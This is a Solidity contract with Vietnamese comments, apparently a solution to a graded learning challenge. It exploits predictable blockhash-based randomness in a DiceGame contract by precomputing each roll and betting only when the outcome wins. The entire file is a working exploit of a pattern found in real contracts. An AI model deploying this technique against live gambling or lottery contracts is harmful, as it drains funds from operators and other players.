pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

/**
 * @title RiggedRoll - khai thác "tính ngẫu nhiên" yếu của DiceGame
 * @notice DiceGame tạo số ngẫu nhiên từ keccak256(blockhash(block.number - 1), address(diceGame), nonce).
 *         Cả ba đầu vào đều công khai và KHÔNG đổi trong cùng một giao dịch, nên một hợp đồng khác
 *         chạy trong cùng block tính được đúng con số đó trước khi gọi rollTheDice().
 *         RiggedRoll chỉ đổ xúc xắc khi chắc chắn thắng (roll <= 5), ngược lại revert để không mất tiền cược.
 */
contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    /// @notice Mức cược tối thiểu mà DiceGame yêu cầu
    uint256 public constant ROLL_COST = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Cho phép nạp ETH (từ faucet/ví) để có tiền cược
    receive() external payable {}

    /// @notice Dự đoán kết quả rồi chỉ đổ xúc xắc khi biết chắc sẽ thắng
    function riggedRoll() external {
        uint256 available = address(this).balance;
        if (available < ROLL_COST) revert NotEnoughETH(ROLL_COST, available);

        // Tái tạo ĐÚNG công thức của DiceGame.rollTheDice() trong cùng block
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   Predicted roll:", roll);

        // DiceGame trả thưởng khi roll <= 5; mọi số khác thì dừng lại, không tốn tiền cược
        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    /// @notice Owner rút tiền thưởng (đang nằm trong RiggedRoll) về một địa chỉ bất kỳ
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool success, ) = payable(_addr).call{ value: _amount }("");
        if (!success) revert WithdrawFailed(_addr, _amount);
    }
}
